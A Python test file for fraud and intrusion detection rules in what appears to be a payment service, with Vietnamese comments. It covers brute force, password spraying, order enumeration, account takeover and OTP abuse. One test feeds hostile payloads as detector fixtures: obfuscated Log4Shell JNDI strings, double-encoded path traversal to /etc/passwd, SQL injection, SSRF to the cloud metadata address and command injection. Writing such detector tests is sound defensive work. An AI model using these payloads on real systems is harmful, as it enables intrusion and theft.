"""Kiểm các cách lách rule thường gặp: mỗi test là một cách kẻ tấn công né ngưỡng."""
from datetime import datetime, timedelta

from app.agents.detect import rule_ato, rule_brute, rule_enum, rule_exploit, rule_ipn, rule_mule, rule_otp

T = datetime(2026, 11, 23, 9)
_n = [0]


def ev(t, **kw):
    _n[0] += 1
    base = {"id": _n[0], "ts": t, "user": "", "ip": "1.1.1.1", "device": "", "method": "POST", "endpoint": "/api/login",
            "status": 200, "result": "success", "event_type": "login", "extra": {}}
    base.update(kw)
    return base


def test_distributed_credential_stuffing_one_account_many_ips():
    evs = [ev(T + timedelta(seconds=40 * i), user="user0042", ip=f"10.0.{i}.1", status=401, result="fail") for i in range(6)]
    s = [x for x in rule_brute(evs) if x.entity_type == "user"]
    assert s and s[0].entity == "user0042" and s[0].features["distinct_ips"] >= 3


def test_slow_brute_force_gap_over_5_minutes():
    evs = [ev(T + timedelta(minutes=6 * i), user="u1", status=401, result="fail") for i in range(10)]
    assert not rule_brute(evs)  # 10 lần vào cùng một tài khoản trong 54 phút: dưới ngưỡng dò chậm, không phải rải mật khẩu
    # từng đợt 2 lần sai, cách nhau 6 phút: mỗi đợt dưới ngưỡng 5, nhưng 16 lần trong 42 phút
    evs = [ev(T + timedelta(minutes=6 * (i // 2), seconds=i % 2), user=f"u{i}", status=401, result="fail") for i in range(16)]
    s = rule_brute(evs)
    assert s and all(x.features.get("slow") for x in s)


def test_single_forged_ipn_is_enough():
    s = rule_ipn([ev(T, endpoint="/merchant/ipn", event_type="ipn", status=400, result="fail", extra={"sig_valid": False})])
    assert len(s) == 1


def test_bola_returning_200_is_detected():
    evs = [ev(T + timedelta(seconds=i), user="user0007", method="GET", endpoint=f"/api/payments/ORD{100000 + i}",
              event_type="order_view", status=200) for i in range(30)]
    assert rule_enum(evs)


def test_slow_enumeration_over_an_hour():
    evs = [ev(T + timedelta(minutes=2.5 * i), user="user0007", method="GET", endpoint=f"/api/payments/ORD{100000 + i}",
              event_type="order_view", status=403, result="fail") for i in range(22)]
    s = rule_enum(evs)
    assert s and s[0].features.get("slow")


def test_ato_drain_to_existing_beneficiary():
    evs = [ev(T, user="user0099", ip="192.0.2.9", device="Samsung Galaxy S23", extra={"new_device": True, "new_ip": True}),
           ev(T + timedelta(minutes=2), user="user0099", ip="192.0.2.9", endpoint="/api/transfer", event_type="transfer",
              extra={"amount": 9_000_000, "balance_before": 10_000_000})]
    s = rule_ato(evs)
    assert s and s[0].features["transfer_ratio"] == 0.9


def test_ato_new_ip_only_small_transfer_not_flagged():
    evs = [ev(T, user="user0099", extra={"new_ip": True}),
           ev(T + timedelta(minutes=2), user="user0099", endpoint="/api/transfer", event_type="transfer",
              extra={"amount": 100_000, "balance_before": 10_000_000})]
    assert not rule_ato(evs)


def test_exploit_double_encoding_and_log4j_obfuscation():
    evs = [ev(T, method="GET", endpoint="/api/payments/%252e%252e%252f%252e%252e%252fetc%252fpasswd", event_type="other", status=404),
           ev(T, method="GET", endpoint="/api/me", event_type="other", extra={"ua": "${${lower:j}${::-n}di:ldap://x/a}"}),
           ev(T, method="GET", endpoint="/api/me", event_type="other", extra={"hdr": "${jndi:rmi://x/a}"}),
           ev(T, user="admin' OR 1=1--", status=401, result="fail"),
           ev(T, method="GET", endpoint="/api/me", event_type="other", extra={"query": "url=http://169.254.169.254/latest/meta-data"}),
           ev(T, method="GET", endpoint="/api/me", event_type="other", extra={"query": "cmd=;cat /etc/hosts"})]
    s = rule_exploit(evs)
    sig = set(s[0].features["signatures"])
    assert "CVE-2021-44228" in s[0].features["cves"]
    assert {"Path traversal", "SSRF tới metadata/nội bộ", "Command injection"} <= sig
    assert any(n.startswith("SQL injection") for n in sig)


def test_exploit_no_false_positive_on_normal_search():
    evs = [ev(T, method="GET", endpoint="/api/me", event_type="other", extra={"query": "q=select promo or voucher&page=2"}),
           ev(T, method="GET", endpoint="/api/payments/ORD100001", event_type="order_view", extra={"ua": "MoMo/4.2 (iPhone; iOS 18.1)"})]
    assert not rule_exploit(evs)


def test_mule_second_wave_not_hidden_by_old_window():
    """Đợt lừa đảo thứ hai vào cùng tài khoản vẫn ra tín hiệu chứa giao dịch mới (không bị cửa sổ cũ che)."""
    evs = []
    for k, u in enumerate(("a", "b", "c", "d", "e", "f")):
        evs.append(ev(T + timedelta(minutes=10 * k), user=u, endpoint="/api/transfer", event_type="transfer",
                      extra={"to": "0388000999", "amount": 500_000}))
    s = rule_mule(evs)
    assert s and evs[-1]["id"] in s[0].evidence_ids


def test_distributed_brute_latest_window_kept():
    evs = [ev(T + timedelta(minutes=2 * i), user="user0042", ip=f"10.9.{i}.1", status=401, result="fail") for i in range(14)]
    s = [x for x in rule_brute(evs) if x.entity_type == "user"]
    assert s and evs[-1]["id"] in s[0].evidence_ids


def test_very_slow_password_spray_from_one_ip():
    # 12 tài khoản khác nhau, mỗi 25 phút một lần, trong 4,6 giờ: dưới ngưỡng 15 lần/giờ nhưng là rải mật khẩu
    evs = [ev(T + timedelta(minutes=25 * i), user=f"u{i}", status=401, result="fail") for i in range(12)]
    s = rule_brute(evs)
    assert s and s[0].features.get("spray") and s[0].features["distinct_users"] == 12


def test_campus_nat_with_many_successes_is_not_a_spray():
    # IP chung của trường: 12 người gõ sai rải rác nhưng có rất nhiều lần đăng nhập thành công
    evs = [ev(T + timedelta(minutes=25 * i), user=f"u{i}", status=401, result="fail") for i in range(12)]
    evs += [ev(T + timedelta(minutes=25 * i, seconds=30), user=f"u{i}") for i in range(12)]
    evs += [ev(T + timedelta(minutes=7 * i), user=f"s{i}") for i in range(30)]
    assert not [x for x in rule_brute(evs) if x.features.get("spray")]


def test_brute_force_split_across_ips_without_success():
    # 3 IP, mỗi IP 3 lần sai (dưới ngưỡng 5), 9 tài khoản khác nhau trong 2 phút, không IP nào đăng nhập được
    evs = [ev(T + timedelta(seconds=13 * i), user=f"u{i}", ip=f"203.0.113.{i % 3}", status=401, result="fail") for i in range(9)]
    s = [x for x in rule_brute(evs) if x.entity_type == "ipgroup"]
    assert s and s[0].features["distinct_ips"] == 3 and s[0].features["distinct_users"] == 9


def test_users_who_mistype_then_log_in_are_not_grouped():
    # người dùng thật ở nhiều IP gõ sai một lần rồi đăng nhập được: IP có lần thành công nên không gộp
    evs = []
    for i in range(9):
        evs.append(ev(T + timedelta(seconds=13 * i), user=f"u{i}", ip=f"198.51.100.{i}", status=401, result="fail"))
        evs.append(ev(T + timedelta(seconds=13 * i + 5), user=f"u{i}", ip=f"198.51.100.{i}"))
    assert not [x for x in rule_brute(evs) if x.entity_type == "ipgroup"]


def test_enumeration_over_three_hours_mostly_denied():
    # 40 mã khác nhau, mỗi 4,5 phút một lần (khoảng 13 mã/giờ, dưới ngưỡng 20/giờ), phần lớn bị từ chối
    evs = [ev(T + timedelta(minutes=4.5 * i), user="user0007", method="GET", endpoint=f"/api/orders/ORD{700000 + i}",
              event_type="order_view", status=404 if i % 6 else 200, result="fail" if i % 6 else "success") for i in range(40)]
    s = rule_enum(evs)
    assert s and s[0].features["distinct_orders"] >= 30


def test_single_wrong_otp_from_emulator_or_script():
    one = [ev(T, user="user0150", endpoint="/api/transfer", event_type="transfer", status=401, result="fail",
              device="Nox Player 7 / Android 9", extra={"reason": "otp_invalid"})]
    assert rule_otp(one)
    script = [dict(one[0], id=one[0]["id"] + 100000, device="python-requests/2.31")]
    assert rule_otp(script)
    phone = [dict(one[0], id=one[0]["id"] + 200000, device="iPhone 15 / iOS 18.1")]
    assert not rule_otp(phone)  # điện thoại thật nhập sai một lần: người dùng gõ nhầm
